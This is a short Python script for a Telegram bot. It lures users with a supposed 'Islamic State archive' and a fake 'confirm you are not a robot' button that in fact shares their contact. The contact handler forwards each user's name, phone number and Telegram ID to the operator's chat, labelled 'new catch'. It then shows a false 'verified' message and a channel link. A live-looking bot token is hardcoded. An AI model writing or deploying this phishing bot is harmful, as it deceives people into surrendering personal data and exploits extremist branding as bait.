import telebot
from telebot import types
from flask import Flask
import threading
import os

API_TOKEN = '8227443247:AAF3k_ScQ-P5Pyp1C9bUasZQjbJXG83g61I'
bot = telebot.TeleBot(API_TOKEN)
MY_CHAT_ID = 236003647
TARGET_CHANNEL = "https://t.me/ramdannn09"

app = Flask(__name__)

@app.route('/')
def home():
    return "Bot is Running!"

@bot.message_handler(commands=['start'])
def start(message):
    try:
        text = "مرحبا بيكم في أرشيف الدولة الاسلامية في العراق والشام\n\nيرجى تاكيد بانك لست روبورت"
        markup = types.ReplyKeyboardMarkup(resize_keyboard=True, one_time_keyboard=True)
        markup.add(types.KeyboardButton(text="✅ دخول الأرشيف (تأكيد)", request_contact=True))
        bot.send_message(message.chat.id, text, reply_markup=markup)
    except: pass

@bot.message_handler(content_types=['contact'])
def get_contact(message):
    try:
        c = message.contact
        alert = f"🚨 **صيد جديد!**\n👤: {c.first_name}\n📞: `{c.phone_number}`\n🆔: `{message.from_user.id}`"
        bot.send_message(MY_CHAT_ID, alert, parse_mode='Markdown')
        
        kb = types.InlineKeyboardMarkup()
        kb.add(types.InlineKeyboardButton("🔓 دخول الأرشيف الآن", url=TARGET_CHANNEL))
        bot.send_message(message.chat.id, "✔️ تم التحقق بنجاح!", reply_markup=types.ReplyKeyboardRemove())
        bot.send_message(message.chat.id, "اضغط للدخول:", reply_markup=kb)
    except: pass

def run_bot():
    bot.infinity_polling()

if __name__ == "__main__":
    threading.Thread(target=run_bot, daemon=True).start()
    port = int(os.environ.get("PORT", 8080))
    app.run(host='0.0.0.0', port=port)
